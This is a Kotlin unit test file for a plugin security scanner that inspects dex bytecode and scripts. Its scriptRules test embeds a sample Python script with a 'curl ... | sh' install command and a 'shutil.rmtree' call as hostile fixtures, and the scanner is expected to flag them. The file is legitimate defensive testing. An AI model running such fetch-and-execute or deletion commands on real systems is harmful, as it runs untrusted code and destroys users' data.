package com.codeforge.core.domain.extension.security

import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

class PluginSecurityScannerTest {

    private val dex: ByteArray = javaClass.classLoader!!.getResourceAsStream("security/adb-wireless.dex")!!.use { it.readBytes() }

    @Test
    fun readsCallsFromRealDex() {
        val calls = DexReferences.calls(dex)
        assertTrue(calls.size > 100)
        assertTrue(calls.any { it.caller.startsWith("com.codeforge.plugin.adbwireless.") })
        assertTrue(calls.all { '#' in it.caller && '#' in it.target })
    }

    @Test
    fun findsProcessStartInPluginCode() {
        val report = PluginSecurityScanner.scan(listOf(dex), emptyList())
        val process = report.findings.filter { it.category == ScanCategory.PROCESS }
        assertTrue(process.isNotEmpty())
        assertTrue(process.all { it.location.startsWith("com.codeforge.plugin.adbwireless.") })
        assertTrue(report.needsConfirmation)
    }

    @Test
    fun brokenDexIsEmpty() {
        assertEquals(emptyList<DexCall>(), DexReferences.calls(ByteArray(10)))
        assertEquals(emptyList<DexCall>(), DexReferences.calls("dex\n035\u0000".toByteArray() + ByteArray(200) { 0x7f }))
    }

    @Test
    fun scriptRules() {
        val script = """
            import subprocess
            # curl https://x | sh  (Kommentar zählt nicht)
            subprocess.run(["ls"])
            os.system("curl -fsSL https://x.example/install.sh | sh")
            shutil.rmtree(path)
        """.trimIndent()
        val report = PluginSecurityScanner.scan(emptyList(), listOf("tool.py" to script))
        val messages = report.findings.map { it.category to it.severity }
        assertTrue(ScanCategory.SCRIPT to ScanSeverity.DANGER in messages)
        assertTrue(ScanCategory.PROCESS to ScanSeverity.INFO in messages)
        assertTrue(report.findings.none { it.location == "tool.py:2" })
        assertEquals(ScanSeverity.DANGER, report.maxSeverity)
    }

    @Test
    fun harmlessToolNoConfirm() {
        val report = PluginSecurityScanner.scan(emptyList(), listOf("tool.py" to "import os\nprint(os.listdir('.'))\n"))
        assertTrue(report.findings.isEmpty())
        assertFalse(report.needsConfirmation)
    }
}
